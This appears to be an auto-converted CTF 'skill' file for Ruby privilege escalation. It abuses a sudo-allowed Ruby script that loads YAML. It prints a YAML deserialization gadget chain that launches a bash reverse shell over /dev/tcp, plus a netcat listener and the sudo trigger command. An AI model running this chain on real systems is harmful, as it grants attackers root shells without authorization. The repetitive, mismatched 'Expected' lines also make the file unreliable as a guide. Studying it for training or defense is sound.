---
id: challenge-ruby-privilege-escalation-46f1e4
name: ruby privilege escalation
description: Check if the current user could run the ruby script as root privilege. If the sample.rb contains the “File.read(’sample.yml’)”, modify the YAML file as follow: Then start listener in local machine. Now run the sudo command.
category: pwn
triggers: [ruby privilege escalation, general, unknown, ruby, privilege, escalation]
tools: [netcat, file]
artifacts: [.yml]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-exploit-notes-4ece13248399
source_type: challenge
version: 1.0.0
level: technique
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# ruby privilege escalation

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-exploit-notes-4ece13248399.json` (`TECH-F010CA011384CB69`)
**Source validation:** `imported`

## When to use

- ruby privilege escalation
- general
- Unknown

## Steps

### 1. Remote Code Execution with YAML

Check if the current user could run the ruby script as root privilege. If the sample.rb contains the “File.read(’sample.yml’)”, modify the YAML file as follow: Then start listener in local machine. Now run the sudo command. Documented artifact: --- - !ruby/object:Gem::Installer i: x - !ruby/object:Gem::SpecFetcher i: y - !ruby/object:Gem::Requirement requirements: !ruby/object:Gem::Package::TarReader io: &1 !ruby/object:Net::BufferedIO io: &1 !ruby/object:Gem::Package::TarReader::Entry read: 0 header: "abc" debug_output: &1 !ruby/object:Net::WriteAdapter socket: &1 !ruby/object:Gem::RequestSet sets: !ruby/object:Net::WriteAdapter socket: !ruby/module 'Kernel' method_id: :system git_set: "bash -c 'bash -i >& /dev/tcp// 0>&1'" method_id: :resolve

**Expected:** (root) NOPASSWD: /usr/bin/ruby sample.rb

### 2. Remote Code Execution with YAML (command 2)

Check if the current user could run the ruby script as root privilege. If the sample.rb contains the “File.read(’sample.yml’)”, modify the YAML file as follow: Then start listener in local machine. Now run the sudo command.

```bash
nc -lvnp
```

**Expected:** (root) NOPASSWD: /usr/bin/ruby sample.rb

### 3. Remote Code Execution with YAML (command 3)

Check if the current user could run the ruby script as root privilege. If the sample.rb contains the “File.read(’sample.yml’)”, modify the YAML file as follow: Then start listener in local machine. Now run the sudo command.

```bash
sudo /usr/bin/ruby sample.rb
```

**Expected:** (root) NOPASSWD: /usr/bin/ruby sample.rb

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
